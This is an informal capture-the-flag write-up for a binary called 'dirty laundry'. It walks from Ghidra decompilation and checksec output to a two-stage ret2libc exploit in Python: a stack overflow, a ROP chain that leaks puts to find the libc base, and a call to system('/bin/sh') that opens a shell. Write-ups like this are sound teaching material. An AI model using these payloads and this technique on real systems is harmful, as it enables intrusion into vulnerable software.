# dirty laundry

same

anyways

here's some functions from what i could get from ghidra

```c

undefined8 main(void)

{
  setup();
  check_status(0);
  puts("--- Laundromat v2.0 ---");
  vuln();
  return 0;
}


void check_status(int param_1)

{
  if (param_1 == -0x3ca1bea1) {
    puts("Congratulations... jk...");
  }
  return;
}


void vuln(void)

{
  undefined1 local_48 [64];
  
  puts("The washing machine is running...");
  printf("Add your laundry: ");
  read(0,local_48,256);
  printf("Laundry complete");
  return;
}

```

lets do a checksec see what's up

```
[shaurya@omen-arch dirtylaundry]$ checksec file chal

  _____ _    _ ______ _____ _  __ _____ ______ _____
 / ____| |  | |  ____/ ____| |/ // ____|  ____/ ____|
| |    | |__| | |__ | |    | ' /| (___ | |__ | |
| |    |  __  |  __|| |    |  <  \___ \|  __|| |
| |____| |  | | |___| |____| . \ ____) | |___| |____
 \_____|_|  |_|______\_____|_|\_\_____/|______\_____|

RELRO          Stack Canary     CFI                NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  NO SHSTK & NO IBT  NX enabled  PIE Disabled  No RPATH  No RUNPATH  31 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          1            chal
[shaurya@omen-arch dirtylaundry]$ 
```

no canary, no pie, nx is on, relro is partial and we have to get shell... 

this requires a libc leak, so let's get `libc.so.6` into directory in place for this

first our buffer is 72 bytes (64+8 bytes rbp) because of

`undefined1 local_48 [64];`

we use a pop rdi gadget; pop r14; ret; (located at 0x4011a7) which i found through doing ROPgadget.

ret itself is also a one instruction return gadget, so in the first chain we use it to adjust the stack before returning to main

```py
leak_payload = b"A" * OFFSET
leak_payload += p64(pop_rdi_r14) # use the gadget
leak_payload += p64(elf.got["puts"]) # address of puts goes into rdi
leak_payload += p64(0) # goes into r14
leak_payload += p64(elf.plt["puts"])
leak_payload += p64(ret) # alignment before main
leak_payload += p64(elf.symbols["main"])
```

with the leak of the address of libc we get through this code -

```py
puts_leak = u64(p.recvn(6).ljust(8, b"\x00")) # pad to 8 bytes w/ zeroes (i learnt about rjust ljust today lmao)
log.success(f"puts leak: {hex(puts_leak)}")

libc.address = puts_leak - libc.symbols["puts"] # baby base calculation
log.success(f"libc base: {hex(libc.address)}")
``` 

we can now build the second payload which involves doing system("/bin/sh")

```py
shell_payload = b"A" * OFFSET
shell_payload += p64(pop_rdi_r14) # same deal, use the gadget
shell_payload += p64(next(libc.search(b"/bin/sh\x00"))) # load the /"bin/sh" string into the gadget
shell_payload += p64(0) # extra stuff going into r14 anyway
shell_payload += p64(libc.symbols["system"]) # address of system
```

and there we go 
```
Laundry complete$ whoami
ctf
$ ls
chal
flag.txt
$ cat flag.txt
nite{flag2}
$  
```

ghidra font looks so weird on bigger resolutions